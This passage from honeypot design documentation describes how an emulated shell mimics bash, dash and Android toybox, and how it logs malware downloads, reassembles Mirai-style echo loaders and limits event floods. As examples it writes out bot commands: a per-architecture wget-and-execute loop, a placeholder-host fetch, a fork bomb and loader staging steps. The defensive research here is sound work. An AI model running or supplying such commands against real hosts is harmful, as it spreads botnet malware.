  `crates/sensor-framework/src/shell/eval.rs`), not split on whitespace. Quotes and backslashes,
  `$VAR`, `${VAR:-w}`, `$?`, `$$`, `$0`, `$!`, `$#`, `$1..`, `$(( ))` (64-bit wrapping;
  division by zero prints bash's `division by 0 (error token is "0")`), `$( )` and backticks, `~`,
  field splitting at `$IFS` and globbing over the fake filesystem (1,024-name cap) expand in
  POSIX order (`crates/sensor-framework/src/shell/expand.rs`, `crates/sensor-framework/src/shell/arith.rs`).
  Redirections (`>`, `>>`, `<`, here-documents, `N>&M`, `>&-`, `/dev/null`) are opened before the
  command runs and apply to a whole loop or group as well as a simple command; a bash target
  that expands to other than one word is `-bash: WORD: ambiguous redirect`. Pipelines run every
  stage, feeding each the one before, and take the last stage's status; `&&` and `||` decide on
  status alone; `!`, `( )`, `{ }`, `if`, `for`, `while` and `until` run with the state-copy rules
  (`( )`, a pipeline stage, `$( )` and `&` get a copy of the working directory and variables;
  `{ }` does not). A trailing `&` runs the command at once and, in an interactive login shell,
  prints `[N] PID`. An unfinished construct waits for more input under the PS2 prompt `> ` (64
  lines or 64 KiB at most). `case WORD in pat|pat) list ;; ... esac` runs the first arm whose
  pattern matches (unquoted `*`, `?` and `[..]` glob, a quoted one is literal, a `/` matches);
  no match is status 0. Constructs outside this subset (`[[ ]]`, `(( ))`, `coproc`, `$'..'`,
  `${x##*/}`, brace expansion, `<<<`, arrays, process substitution) parse and are skipped with
  status 0 and no output (under dash, which has none of `[[ ]]`, `(( ))`, `coproc`, `$'..'`,
  brace expansion, `<<<`, `|&` or arrays, those read as the plain text or subshells dash reads); what
  bash and dash also reject prints their syntax error and status 2. dash's wording is its own
  (`crates/sensor-framework/src/shell/eval.rs#FakeShell::syntax_error_text`): `word unexpected`
  for a plain word, a quoted name for a reserved word or operator, `(expecting "fi")` where the
  grammar waited for one token, `end of file unexpected`, and the fixed complaints
  `Bad for loop variable`, `Unterminated quoted string`, `EOF in backquote substitution`,
  `Missing '}'` and `Missing '))'`; `Bad fd number`, `Bad substitution` and an arithmetic
  division by zero end the shell with status 2 when the word runs.
  `read`, `export`, `unset`, `set`, `shift`, `umask`, `break`, `continue`, `return`, `local`,
  `builtin`, `cd`, `exit` act on the shell itself
  (`crates/sensor-framework/src/shell/builtins.rs`); `source`, `.` and `eval` only record intent.
  Shell functions run (`crates/sensor-framework/src/shell/eval.rs#FakeShell::call_function`).
  `name() body` and, in bash, `function name [()] body` store the body; a call runs it in the same
  shell with its own `$1`..`$n`, `$#` and `$@` (put back afterwards, `$0` unchanged), its own
  `local` variables (restored on return; dash keeps the value of a bare `local x`, bash unsets
  it), no enclosing loop for `break`, and `return [n]` for the status, which otherwise is the
  last command's. A function is found before a builtin or a file; `command` and `builtin` skip
  it, and a program another command starts (`env f`, `sh -c f`) does not see it. A redirection
  written after the body applies at each call. A subshell, a pipeline stage and `$( )` get a copy
  of the functions and lose what they define. dash refuses a special builtin (`set`, `export`,
  `:`, `return`, `local` ...) or a name that is not an identifier as
  `Syntax error: Bad function name`, before running anything on that line, and has no `function`
  keyword; bash takes any
  literal word as a name (a quoted or expanded one is "not a valid identifier"), needs a compound
  command for the body and rejects the rest with its syntax error, and defines functions named
  like builtins. `type f` and `command -V f` say `f is a function` and print the parsed body in
  bash's own layout (`crates/sensor-framework/src/shell/fnprint.rs#bash_function_text`), and
  `f is a shell function` in dash; `set` lists bash's functions after its variables; `unset -f`
  removes one (bash's `unset f` does too when no variable has the name); `export -f` hands one to a
  bash started afterwards (dash has no such option); `$FUNCNAME` and `FUNCNEST` are bash's. In a
  `bash -c` shell a diagnostic made inside a function is prefixed `environment: line 1:`.
  Recursion and work are bounded: at most 10 functions run at once and each call costs the line
  256 steps of its allowance. Past the cap dash says `Maximum function recursion depth (1000)
  reached` and exits 2 (its wording, at a limit far deeper than the shell's), and bash, which
  without `FUNCNEST` has no limit and dies of a stack overflow without a word, ends the process
  with status 139 and no output (the session keeps going; only the rest of the line is dropped);
  `FUNCNEST=N` gives bash's `f: maximum function nesting level exceeded (N)`. A fork bomb
  `:(){ :|:& };:` therefore returns at once in bash, and dash refuses the name `:`. A shell holds
  128 functions at most, their text counts against the connection's content allowance with the
  variables, and a refused definition is silent with status 1. Not modeled: `declare -f` and
  `typeset -f` (the commands do not exist), `readonly -f`, a dash status above 255 from
  `return`, bash's per-command line numbers in `environment: line N:`, and the exported function
  entries `BASH_FUNC_name%%` in `env`. mksh follows bash's grammar and bash's `local` only inside
  `function name {` bodies; no mksh was available to check it against `[inferred]`.
  Aliases are text the lexer substitutes at command position while it reads a line
  (`crates/sensor-framework/src/shell/lex.rs#lex_with_aliases`, `crates/sensor-framework/src/shell/alias.rs`),
  so a value may hold operators, quotes or a here-document, an alias is in force from the next line
  and never on the line that defines it, a value ending in a blank lets the next word be an alias,
  a name is not expanded inside its own value, and a word that is quoted, a `case` pattern or a
  redirection target is no alias. bash lists sorted as `alias NAME='VALUE'` (`alias -- -x=..` for
  a name starting with `-`), refuses a name holding a blank, quote, `$`, `/`, backtick or shell
  metacharacter, and its `alias -p` on an empty table ends before reading its operands; dash lists
  `NAME='VALUE'` in the order of its 39-bucket hash table, takes any name and treats `-p` and `--`
  as names to look up; `type` says `x is aliased to `echo hi'` (dash: `x is an alias for echo
  hi`) and `command -v` prints the definition. A bash that runs a script (`bash -c`, an SSH exec,
  `bash FILE`) expands none unless `shopt -s expand_aliases` ran, and dash always does; a script
  that mentions `alias` is read a line at a time so a definition reaches the lines after it. A
  shell started from another has no aliases, a subshell has a copy. At most 128 aliases of up to
  4096 bytes each (names 255), counted against the content allowance; one text expands at most 64
  aliases and grows to at most 256 KiB. `shopt` keeps and lists bash's 53 `shopt` and 27 `set -o`
  settings with the container's defaults (`~/.bashrc` effects such as `histappend` are not applied
  [unverified]); only `expand_aliases` changes behavior, and dash and the phone do not have it.
  The phone's alias output is dash's, sorted [inferred]. Not modeled: `$'..'` values (the
  command that holds one is skipped, as everywhere), and alias expansion inside `eval`, which runs
  nothing.
  `trap` (`crates/sensor-framework/src/shell/trap.rs`) keeps, lists, ignores (`trap '' INT`) and
  resets handlers as the two shells do: bash lists `trap -- 'CMD' SIGINT` in signal order with
  `EXIT` first and `DEBUG`, `ERR`, `RETURN` last, reads names in any case with or without `SIG`,
  `RTMIN+N`, and the numbers 0 to 64 (32 and 33 listed by number), has `-l` and `-p`; dash lists
  `trap -- 'CMD' INT` with bare names (16, 32 and 33 by number), takes no option (`-p` and `-l`
  end the shell with status 2), stops at the first signal it cannot read (`trap: NAME: bad trap`),
  and has no pseudo-signals; a first operand that is a signal (dash) or a number (bash) resets
  every operand. No signal is delivered except one a shell sends itself (`kill -USR1 $$` runs the
  handler; an ignored one does nothing). The `EXIT` handler runs when the shell ends: after
  `logout` or `exit` for a login or nested shell, at the end of a script, an SSH exec string, a
  subshell, a pipeline stage or a command substitution, with `$?` as the status it ended with,
  which stays unless the handler calls `exit`; none runs when `exec` replaces the shell, a
  subshell lists its parent's handlers until it sets one and runs none of them, and a bash started
  from this one lists only the signals that are ignored. bash's `DEBUG` handler runs before each
  simple command (and each trip of a `for`, and a `case`) outside functions, and `ERR` after a
  failing simple command, pipeline or subshell that nothing tests; `RETURN` is kept and listed
  and never run, as in a bash whose functions do not trace; `$BASH_COMMAND` is not set. A session
  that ends by the client hanging up runs no handler, since nothing could show its output. A
  handler is at most 4096 bytes, one per signal, counted against the content allowance. The
  phone's `trap` is dash's [inferred]. Not modeled: a default-disposition signal to the shell's
  own pid (`kill -9 $$` does not end the session).
  `exec` (`crates/sensor-framework/src/shell/exec.rs`) with redirections and no command changes the
  shell's own descriptors for good: `exec 3>file`, `exec 4<file` (read with `read -u 4` or `<&4`,
  from where the last read stopped), `exec >/dev/null 2>&1`, `exec 3>&-`. They are inherited by
  later commands, functions, subshells and the shells the session starts, and a copy of a descriptor
  that is not open is `N: Bad file descriptor`. A write to a closed descriptor is reported in the
  writer's words (`-bash: echo: write error: Bad file descriptor` in bash, `echo: echo: I/O error` in
  dash, `NAME: write error: ...` from a program, `cat: standard output: ...`). A prompt goes to
  standard error, so `exec 2>/dev/null` silences it; `exec <file` at the terminal runs the file's
  commands and ends the session. bash holds descriptors up to 63; dash only 0 to 9. `exec CMD`
  replaces the shell: the rest of the script, and the `EXIT` handler, never run; in a subshell, a
  pipeline stage or a command substitution it ends only that process. A command with no file
  behind it (a builtin or a function) is `exec: NAME: not found` (127), a directory or non-
  executable file 126; bash goes on at the terminal after a failure, a script and dash end. A
  script that ends that way still runs its `EXIT` handler: dash keeps 127 or 126, bash runs none
  for 126 and, after a missing command, exits with the status the handler's last command left.
  `exec bash`/`exec sh` at the terminal replaces the shell by a fresh one that keeps only the
  exported variables. bash's `-c`, `-l` and `-a NAME` are taken; dash's `exec -z` is the command
  `-z`. A download run through `exec` is recorded as one run any other way is. Replies are from
  bash 5.1.16 and dash 0.5.11; the phone's `exec` is dash's [inferred]. Not modeled: `exec` of a
  program that replaces the shell with a different one (the command just runs), and `/dev/tcp`.
  `times` (`crates/sensor-framework/src/shell/timing.rs`) prints the shell's own user and system CPU
  time, then its children's, from the same process model `time` uses: a command started from a file
  adds to the children, `dd` to their system time, and the shell spends a 2 ms base plus a share of
  that. bash and the phone's shell print `0m0.002s`, dash `0m0.002000s`; a subshell, a command
  substitution and a `sh -c` are new processes and print zeros. bash takes no option (`times -x` is
  `times: -x: invalid option` and a usage line, status 2) and ignores operands; dash ignores both.
  Real figures vary from run to run, so the fixture pins only the cases that are always zero and the
  option errors, and the growth is pinned by unit tests; the phone's format is bash's [inferred].
  bash's `time [-p]` keyword times a pipeline and reports on the shell's standard error, outside
  the command's own redirections, in bash 5.1's `\nreal\t0m0.019s` (or `-p`'s `real 0.00`) form;
  dash has no such keyword (`sh: 1: time: not found`). Nothing is measured: `sleep` adds what it
  was asked for, `dd` the elapsed time its own summary reports, and each command started from a
  file a fixed process cost, so `time dd ...` reports a `real` no shorter than dd's `copied, S s`
  and `time true` reports zeros (`crates/sensor-framework/src/shell/timing.rs#bash_report`).
  `history` lists what the interactive login shell was typed as `    1  echo one`, under Ubuntu's
  `HISTCONTROL=ignoreboth`, keeping the last 1000 lines and at most 64 KiB of them; a `bash -c`
  (SSH exec) shell keeps none and lists nothing. It starts with the lines of `/root/.bash_history`,
  which exists only when [canary credentials](../operations/canaries.md) are on
  (`crates/sensor-framework/src/shell/builtins.rs#FakeShell::builtin_history`).
  `$$` and `$!` come from a per-session process id seeded from the session id
  (`crates/sensor-framework/src/persona.rs#session_pid`), and the shell's own `/proc/PID` reads as
  `/proc/self`. Words are strings: byte-string arguments are deferred to the command families that
  need binary operands.
- Implemented commands (`dispatch`, `crates/sensor-framework/src/shell/mod.rs#FakeShell::dispatch`): `uname` (real per-flag field
  selection), `id`/`whoami`/`pwd`, `echo` (Gafgyt/BASHLITE `\xHH`-decoding
  handshake returning `GAYFGT`; every `\xHH` and octal escape, `echo` and `printf` alike, writes
  the one byte it names, 0x80 to 0xff included, so a chunk redirected with `>` or `>>` puts the
  attacker's exact bytes in the file, `crates/sensor-framework/src/shell/mod.rs#cmd_echo`, `crates/sensor-framework/src/shell/mod.rs#decode_echo_escapes_into`), `cat` (fakefs plus a special
  `/proc/self/cmdline` returning argv, `crates/sensor-framework/src/shell/read.rs#FakeShell::cmd_cat`), `head` (`-n`/`-c` over a file or a pipe,
  `crates/sensor-framework/src/shell/read.rs#FakeShell::cmd_head`), `more` (copies its input through: the pty pager needs a
  terminal-rows model the shell does not have, `crates/sensor-framework/src/shell/read.rs#FakeShell::cmd_more`) and `hexdump` (only `-e '16/1 "%c"'` with `-n`;
  any other format prints nothing, `crates/sensor-framework/src/shell/read.rs#FakeShell::cmd_hexdump`), `dd` (`if`, `of`, `bs`, `ibs`, `obs`, `count`, `skip`, `seek`,
  `conv=notrunc`, `status`; the bytes are read once at offset `skip*bs` for `bs*count`, bounded by what the line has left, then the record
  lines on stderr, plus GNU's summary whose elapsed time is synthesized; `if=/dev/zero of=FILE` writes its zeros as an O(1)
  fill, up to 1 GiB, so a disk-speed probe gets the size it asked for, `crates/sensor-framework/src/shell/dd.rs#FakeShell::cmd_dd`),
  `wc` (`-c -l -w -m` over a file or a pipe, GNU column widths and `total` row,
  `crates/sensor-framework/src/shell/texttools.rs#FakeShell::cmd_wc`), `od` (`-An -tx1`, `-c`, the default octal words and `-A`
  radixes; other formats print nothing, `crates/sensor-framework/src/shell/texttools.rs#FakeShell::cmd_od`), `grep` (GNU grep 3.7:
  basic, `-E`, `-F` and an approximated `-P` syntax through a linear-time POSIX matcher, with `-i -v -c -n -o -q -s -w -x -l -L
  -h -H -m -e -f -A -B -C -r -Z -a`, GNU's compile-error wordings and status 0/1/2,
  `crates/sensor-framework/src/shell/grep.rs#FakeShell::cmd_grep`, `crates/sensor-framework/src/shell/regex.rs#Regex`),
  `cut` (`-b -c -f -d -s --complement --output-delimiter`, `crates/sensor-framework/src/shell/textproc.rs#FakeShell::cmd_cut`),
  `tr` (GNU coreutils 8.32 over standard input: `-c -C -d -s -t`, the long options and their
  abbreviations, `-A`, `--help` and `--version`; `\NNN` and the C escapes, ranges, the twelve
  `[:class:]` names, `[=c=]`, `[c*n]` and `[c*]` repeats, `[:lower:]`/`[:upper:]` case conversion;
  `-s` squeezes what the last SET names after translation or deletion; every refusal in GNU's words
  with typographic quotes, as the persona's `LANG=C.UTF-8` gives, and the tool names itself as it was
  run. Checked against `/usr/bin/tr` of an `ubuntu:22.04` container. It differs from the phone's
  toybox `tr` in the escapes (`\x41`, `\e`), the classes' order, repeats, `-t` and the wording;
  `crates/sensor-framework/src/shell/tr_gnu.rs#FakeShell::cmd_tr_gnu`; under `busybox` it stays a
  silent success because that applet's refusals are not captured),
  `tee` (`-a`; `-` is a file name, as in GNU; its files are written like a redirection, so a body it saves from the session input is captured,
  `crates/sensor-framework/src/shell/textproc.rs#FakeShell::cmd_tee`), `awk`/`mawk` (an interpreter for mawk 1.3.4's
  language: patterns, `BEGIN`/`END`, fields, arrays, user functions, the string and math built-ins, `printf` through
  glibc-compatible conversions, `getline` and output redirection; `system()`, `cmd | getline` and `print | cmd` run their text
  through this shell's own evaluator; mawk's number output, usage text and error wordings,
  `crates/sensor-framework/src/shell/awk.rs#FakeShell::cmd_awk`, `crates/sensor-framework/src/shell/cfmt.rs`),
  `ls` (sorted, dotfiles hidden without `-a`, which lists `.` and `..` first where `-A` does not;
  one name a line when standard output is no terminal, as over SSH exec or into a pipe; a file operand lists
  itself, files before directories, a `DIR:` heading once there are several operands, a missing
  one is `cannot access` with status 2; `-l` is GNU's long listing from the node facts `stat` prints,
  so a size or mode cannot disagree with `stat`, `wc -c` or `md5sum`, `crates/sensor-framework/src/shell/fileinfo.rs#FakeShell::cmd_ls`),
  `cp`/`rm`/`mkdir` (they change the session's filesystem and report the real errors),
  `wget`/`curl` (canned transcripts, `-O-`/`-qO-` writes body to stdout, a saved
  download becomes a file; `busybox wget` with no URL prints BusyBox 1.30.1's wget usage on
  stderr and exits 1, `crates/sensor-framework/src/shell/busybox.rs#wget_usage`), `ping` (on Ubuntu iputils' report of a
  host that answers every probe, invented and never sent: a dotted address or a name `/etc/hosts` lists answers with a round trip
  that is a function of the address, any other name is `Name or service not known` as `getent hosts` reports it, and the wait is
  charged to `time`, `crates/sensor-framework/src/shell/netclient.rs#FakeShell::cmd_ping`; BusyBox's canned replies on the phone
  and under `busybox ping`), `ssh` (the client of the persona's OpenSSH: `-V` prints the version the banner and the
  `openssh-client` package carry, a bare `ssh` the recorded usage, any reachable-looking destination `Connection timed out` after
  the connect timeout and status 255; it connects to nothing, `crates/sensor-framework/src/shell/netclient.rs#FakeShell::cmd_ssh`),
  `sh`/`bash`/`ash`
  (nested shell; `sh -c "CMD"` (also with `-c` clustered, `sh -lc`, `bash -ec`), `sh FILE` and a script piped to `sh` run their text in a shell level of their own), `enable` (bash's builtin list, since
  Mirai's telnet preamble sends it and only a non-bash says "command not found"), `mount`
  (the fake filesystem's mount table), `busybox` (the real v1.30.1 multi-call banner
  plus applet dispatch; an unlisted name gives `applet not found`),
  `tftp`/`ftpget` (silent; the download url is synthesized from the separate host and file
  arguments as `tftp://host[:port]/file` / `ftp://host[:port]/file`, since neither command
  takes a url token. `tftp` is read in its BusyBox form (`-g -r REMOTE [-l LOCAL] HOST [PORT]`,
  any flag order) and its tftp-hpa one-shot form (`HOST [PORT] -c get REMOTE`, the server last, or
  `get HOST:REMOTE`), with IPv6 hosts in brackets and quoted or escaped arguments; a `tftp` whose
  server or file cannot be read, or would not make a sound url, emits `honeypot_file_download`
  with the raw `command` and no `url`, so the fetcher is never handed a guessed target; a `tftp`
  upload (`-p`, `put`) emits no download event and saves no file,
  `crates/sensor-framework/src/shell/tftp.rs#parse`),
  `chmod` (on the Ubuntu persona, worded as GNU chmod; a missing operand is
  `chmod: cannot access 'x': No such file or directory`, status 1),
  `cp`/`rm`/`mkdir` (silent success), `sleep` (returns at once; GNU's errors for a
  missing or bad interval), `cd`, `exit`/`logout`; an
  unknown command uses the active shell level's diagnostic form, and so does a path that does
  not exist: bash's `No such file or directory`, dash's and mksh's `not found`
  (`crates/sensor-framework/src/shell/mod.rs#FakeShell::invoke_path`).
- BusyBox applet set is a single source of truth (`APPLET_ROWS`, `crates/sensor-framework/src/shell/busybox.rs#APPLET_ROWS`):
  the banner prints those rows and `busybox <applet>` recognizes exactly the names they list, so the
  two cannot contradict. Both are the reference build's own (BusyBox v1.30.1, 263 applets, captured
  from a bare `/bin/busybox`). A listed applet runs its modeled handler when there is one
  (`crates/sensor-framework/src/shell/mod.rs#FakeShell::cmd_busybox`) and otherwise succeeds silently:
  an applet's usage text is printed only where a handler models it (`kill`, `wget` without a
  URL), so none is invented. A name the banner does not list, `curl`
  included (real busybox ships none), gives `applet not found` - matching the real-busybox check
  Mirai/Gafgyt perform.
- Download events come from what a line executes
  (`crates/sensor-framework/src/shell/fetch.rs`). When the evaluator runs a simple command whose
  expanded argument vector is a fetch (`wget`, `curl`, `tftp`, `ftpget`, direct, full-path or
  `busybox` forms, a bare `tftp` the persona has no file for included), the event is built from
  those arguments, so a fetch in a loop, a script run by `sh FILE` or `sh -c`, a command
  substitution, or after a variable assignment or a `case` that chose the binary's name reports the
  URL it named (`for a in mips arm; do wget http://h/$a; done` gives two events). Text that merely
  holds a fetch (an `echo` or `printf` argument, a here-document body, a quoted assignment) reports
  nothing; the script a bot writes with `echo ... >> f` is captured as before and reports its
  fetches on the line that runs it. A URL left holding `$name`, `${..}`, `$(..)` or a backtick, or
  built from a variable that is not set, is not a url: the event carries the command as written and
  no `url`. One event per distinct fetch per input line, the whole line (every script it runs)
  sharing the 8-per-line cap and the connection's 64, so a Mirai `(tftp ... || busybox tftp ...) >
  t` fallback chain yields one event.
  A command word with a slash is the tool only where its path is the tool, decided by the one
  function the executor also uses (`crates/sensor-framework/src/shell/mod.rs#FakeShell::exec_target`):
  `/usr/bin/wget`, `/bin/wget`, `/usr/bin/curl` and `busybox` at its two paths are files the box
  ships, and a relative path counts when the working directory makes it one (`bin/wget` from
  `/usr`). A file the session wrote (`./tftp` after `... -l - > tftp`), a relative path from
  anywhere else, and a path to nothing (`./wget`) are not fetches, and the last runs as a missing
  file (`No such file or directory`; `not found` under dash and mksh) rather than as the applet of
  that name. A saved copy of busybox named `busybox*` is still the multi-call binary and fetches.
  A lexical pass over the line's text is kept as a fallback for evidence the evaluator did not
  reach: a branch the fake's answers skipped (`test -f x && wget URL`), a function that is defined
  and never called (a called one runs, so the evaluator reports its fetches with the URL they
  expanded to: `f() { wget "$1"; }; f URL` is one event), the constructs outside the grammar
  subset, a syntax error, an exhausted budget. A function named like a fetcher runs as the
  function and is not an executed fetch; the text of a line that names one still is reported by
  this pass. It reads the text with the shell's own tokenizer
  (quotes and here-documents honoured), looks only at command position (after `if`/`then`/`do`,
  assignments and `nohup`/`env`/`sudo`/`toybox`-style wrappers) and inside `sh -c 'script'`, and
  adds nothing for a URL the line also executed; a fallback command holding `$name` is reported
  only when the line executed no fetch. Text the tokenizer cannot read (an unterminated quote) is
  scanned by the older whole-line heuristic. A line that only opens a construct (`for ...; do`
  waiting for `done`, a here-document) reports nothing until the construct completes, and one never
  completed reports nothing
  (`crates/sensor-framework/src/shell/fetch.rs#FakeShell::append_downloads`).
- Echo-loader reassembly (`crates/sensor-framework/src/shell/loader.rs`). A Mirai or Mozi loader
  with no usable `wget` uploads a small downloader as `busybox echo -ne '\xNN...' > .i`, then
  `>> .i` per chunk, makes it executable (`chmod 777 .i`, or `cp /bin/ls .j && cat .i>.j && rm .i
  && cp .j .i` where that fails) and runs `./.i a b c d port`. Every step answers as on the
  reference box: the escapes write exact bytes, the writable-directory probe
  (`>/var/run/.x&&cd /var/run;...;>/var/.x&&cd /var`) succeeds for every directory and ends in
  `/var`, `busybox wget` prints its usage, `busybox cat /bin/ls|head -n 1` and `busybox hexdump -e
  '16/1 "%c"' -n 52 /bin/ls` print the recorded x86-64 header bytes, and a missing `./Runn` gets
  the active shell's not-found reply. The file the chunks built is captured as one
  `echo_loader` sample when it is made executable or run, or when the session ends if never run,
  and each chunk's command event names it (a base64 loader's decoded file is a second sample of the
  same kind, also taken when the Android shell's `pm install` is given it); see
  [events-and-signals.md](events-and-signals.md#echo-loader-captures-and-their-keys). Running the
  assembled file executes nothing. When it is an ELF that holds an HTTP request line and its
  arguments are four octets and a port, the shell answers as that downloader does when its server
  cannot be reached: no output and status 1 [inferred: the exact status of the observed sample],
  since this box connects nowhere and so never gets the stage 2 the loader looks for next; any
  other session-made file runs as an empty program (status 0), unless it is built for another CPU
  (next bullet).
- Executing a program built for another CPU fails
  (`crates/sensor-framework/src/shell/arch.rs`). Per-architecture loops
  (`for a in mips mpsl arm4 ... x86_64 x86; do wget .../$a -O .c; chmod +x .c && ./.c && break;
  done`) and the Eclipse busybox-copy trick (`cp /bin/busybox eclipsebox; cat eclipse.mips >
  eclipsebox; ./eclipsebox`) rely on a foreign build failing so the next one is tried. A file is
  judged by its bytes when they are an ELF (class, byte order and `e_machine` against the persona:
  x86_64 on Ubuntu, which also runs 32-bit x86 as the distribution's kernel does, and 32-bit ARM
  of any generation on the Android persona's `armv7l`). The fake fetch applets write a canned HTML
  body, not a binary, so a fetched file is judged by the architecture token in its URL's file name,
  else in its local name (`mips`, `mipsel`/`mpsl`, `arm`/`arm4`..`arm7`/`armv7l`, `aarch64`/`arm64`,
  `ppc`, `sh4`, `m68k`, `spc`/`sparc`, `i586`/`i686`/`x86`, `x86_64`/`amd64`; a whole name part, so
  `alarm` or `mips.sh` name nothing). That origin follows `cp`, `mv` and `cat FILE > DEST`, and any
  other write to the file drops it. A file with neither (a script the session typed, a fetch with
  no token in it) runs silently as before. The refusal is bash 5.1's `bash: ./x: cannot execute
  binary file: Exec format error` (status 126; `-bash:` at the login prompt, `bash: line 1:` for an
  exec request), dash's `sh: 1: ./x: Exec format error` (status 126), both reproduced on Ubuntu
  22.04, and on the Android persona mksh's `sh: ./x: not executable: 32-bit ELF file` (`64-bit`
  for a 64-bit build), read from the AOSP marshmallow-release `external/mksh/src/exec.c`
  (`scriptexec`). TODO: mksh's status is 1 by that source's `errorf` and the phone's exact prefix
  has no device capture [unverified]. Every dash error names the script as typed after `sh` (`.s: 3:`,
  `./x.sh: 1:`, `sub/x.sh: 1:`), or the operand after `sh -c CMD` (`myname: 1:`), and says `sh: 1:`
  for `-c` without one and for a script on standard input, as Ubuntu 22.04's dash does
  (`crates/sensor-framework/src/shell/mod.rs#FakeShell::dash_name`). The stage-2 URL it would have
  requested is emitted as a `honeypot_file_download` marked `derived_from: echo_loader_args`, for
  the vetted fetcher only ([attack-surfaces.md](../security/attack-surfaces.md#malware-fetcher-attacker-directed-outbound)).
- Base64 APK loaders on the Android shell (`crates/sensor-framework/src/shell/loader.rs`,
  `crates/sensor-framework/src/shell/androidsys.rs#FakeShell::pm_install`). An ADB bot that stages an
  APK as `echo -n '<base64>' >> f.b64` per chunk, checks `wc -c < f.b64`, decodes with
  `base64 -d f.b64 > f.dec`, checks the size again and runs `pm install -r f.apk` used to be
  answered `wc: not found` at the first size check, so it rebuilt the file from scratch for ever
  and never decoded or installed anything. The phone now answers each step. The decoded bytes are
  captured as an `echo_loader` sample (SHA-256 of the real APK bytes, not of the base64 text) when
  `pm install` is given the file, or when it is made executable, or at the session's end; the
  base64 text is a second sample at the end. `pm install` prints what `Pm.runInstall` of Android
  6.0.1 prints: `\tpkg: PATH` on standard error, then `Success` on standard output, or `Failure
  [INSTALL_PARSE_FAILED_NOT_APK]` (not a ZIP), `Failure [INSTALL_PARSE_FAILED_BAD_MANIFEST]` (a ZIP
  with no `AndroidManifest.xml` entry) or `Failure [INSTALL_FAILED_INVALID_URI]` [inferred: the
  constant exists, the missing-file path to it was not traced] (no such file). Nothing is
  installed and the package list does not change. Every `shell:<command>` of one ADB connection
  is a shell of its own over the connection's shared filesystem; the assemblies they build are
  shared too, which is what lets chunks sent one command at a time add up
  (`crates/sensor-framework/src/shell/loader.rs#FakeShell::import_assembled`). The connection's
  filesystem budget (`owned_bytes` 196,608) holds the base64 text and the decoded file together,
  so an APK past about 84,000 bytes is refused with `No space left on device` part way through.
- Android toybox applets (`crates/sensor-framework/src/shell/multicall.rs#TOYBOX_APPLETS`). The
  phone's `/system/bin` links the tools a loader checks its staged file with: `wc`, `base64`,
  `md5sum`, `sha1sum`, `sha256sum`, `head`, `tail`, `cut`, `tr`, `od`, `which`, `id`, `mkdir`, `cp`,
  `mv`, `rm`, `sleep` (and the ones it had). Their options, operand counts and error lines follow
  toybox 6.0.1's own parser (`crates/sensor-framework/src/shell/toyopt.rs`): an unknown option is
  `wc: Unknown option z`, `base64 --decode` is `base64: Unknown option decode`, a missing operand is
  `which: Needs 1 argument`. `wc` joins its counts with single spaces and names the file only when
  an operand was given, so `wc -c < f` is the bare number. `base64 -d` is toybox's lenient decoder:
  a stray byte drops the rest of that read and the status stays 0, and `=` ends the decode. The
  names and the source of each applet's presence are in the module doc of `multicall.rs`:
  `base64` and `sha256sum` are linked here although that release links neither, and `xxd`, `dd`,
  `settings` and `monkey` are not offered. A refusal from that parser is preceded by the applet's
  own help text on standard error (`tr: Needs 1 argument` follows `usage: tr [-cds] SET1 [SET2]`
  and its description), because `get_optflags` raises `toys.exithelp` before parsing and
  `error_exit` then calls `show_help`; the strings are `generated/help.h` at the tag
  (`crates/sensor-framework/src/shell/toyopt.rs#help_text`). This is source-verified (`lib/args.c`
  `get_optflags`, `lib/lib.c` `error_exit`, `generated/config.h` `CFG_TOYBOX_HELP 1`), not
  captured from a device; `sha256sum`, which that release lacks, borrows `sha1sum`'s text
  [unverified]. Errors an applet raises after parsing (`tr: set2 can't be empty string`) print no
  help. `getprop`, `setprop` and `ifconfig` are toybox's too
  (in its `ALL_TOOLS` at tag `android-6.0.1_r81`; the release's toolbox has no source for them), so
  `toybox getprop` runs and `toolbox getprop` is `toolbox: no such tool getprop`; `setprop` counts
  its operands as toybox does (`setprop: Need 2 arguments`) and refuses a long or malformed name or
  a long value in toybox's words, and `ifconfig` prints toybox's `Link encap:` listing and
  refuses an unknown interface (`ifconfig: eth9: No such device`) or action
  (`crates/sensor-framework/src/shell/android.rs#FakeShell::cmd_setprop`,
  `crates/sensor-framework/src/shell/netinfo.rs#FakeShell::cmd_ifconfig`).

### Command-event budget (ssh, telnet, adb)

A Mirai-family echo loader runs the same fifty-odd commands per session, several sessions at once
from one address, without pause. One command was one event, so a handful of such bots made telnet
97% of all events and put intake eleven days behind its log
([queue and spool troubleshooting](../troubleshooting/queue-and-spool.md#a-telnet-or-ssh-bot-loop-floods-the-event-log)).
The per-connection cap of 256 cannot see it, since every session stays far under it. Each of the
three sensors therefore holds one budget per source network for the whole process
(`crates/sensor-framework/src/command_flood.rs#CommandEventGate`, carried to every shell of a
connection by `crates/sensor-framework/src/budget.rs#ConnectionBudget::with_command_gate` and
applied as the last step of each line, `crates/sensor-framework/src/shell/mod.rs#FakeShell::gate_events`).

- **Only logging changes.** The command has already run when the gate sees its event: every
  reply, file and capture is the same whether its event is written or summarized.
- **The budget.** A token bucket per source network (IPv4 /24, IPv6 /56, the same key as the
  UDP reply limit), charged one token per `honeypot_command_exec`: a burst of 200, then 12 a
  minute (`PROPOLIS_<SENSOR>_COMMAND_EVENT_RATE_PER_MIN` / `_BURST`, see
  [environment variables](environment-variables.md#standard-sensors-strict-parse---ssh-telnet-http-ftp-redis-adb-catchall-tftp-mqtt-dns)).
  Within it, events are exactly as before.
- **First sightings.** The first time a command *shape* is seen from the network in a 60 s
  window, the command is written in full even with the bucket empty (and takes a token if one is
  left), so a new kind of command always appears. The shape
  (`crates/sensor-framework/src/command_flood.rs#command_shape`) is the line with its payload taken
  out: each run of `\xNN` or `\NNN` escapes, each run of 16 or more hex digits and each
  base64-looking run of 24 or more characters becomes a placeholder, and whitespace runs collapse
  to one space. So a loader's echo chunks, which differ only in their bytes, and its markers,
  whether fixed or random per session, are one shape each; the observed 53-line session is 16
  shapes. A window remembers 128 shapes
  (`crates/sensor-framework/src/command_flood.rs#MAX_TRACKED_COMMANDS`); past that, a new one goes
  by the bucket. Each address's first command event in the window is written too, for up to 64
  addresses of the network (`crates/sensor-framework/src/command_flood.rs#MAX_TRACKED_ADDRESSES`):
  scoring is per address and the budget per network, so a host whose commands all repeat a
  neighbour's would otherwise have no command event at all.
- **Echo-loader chunks are never firsts.** A command event carrying `assembled_file` (one chunk
  of an echo-loader upload) goes by the bucket alone: its bytes are in the `echo_loader` capture,
  and the summary keeps `assembled_file` and the highest suppressed `chunk_index`.
- **Never summarized** (`crates/sensor-framework/src/command_flood.rs#summarizable`): anything that
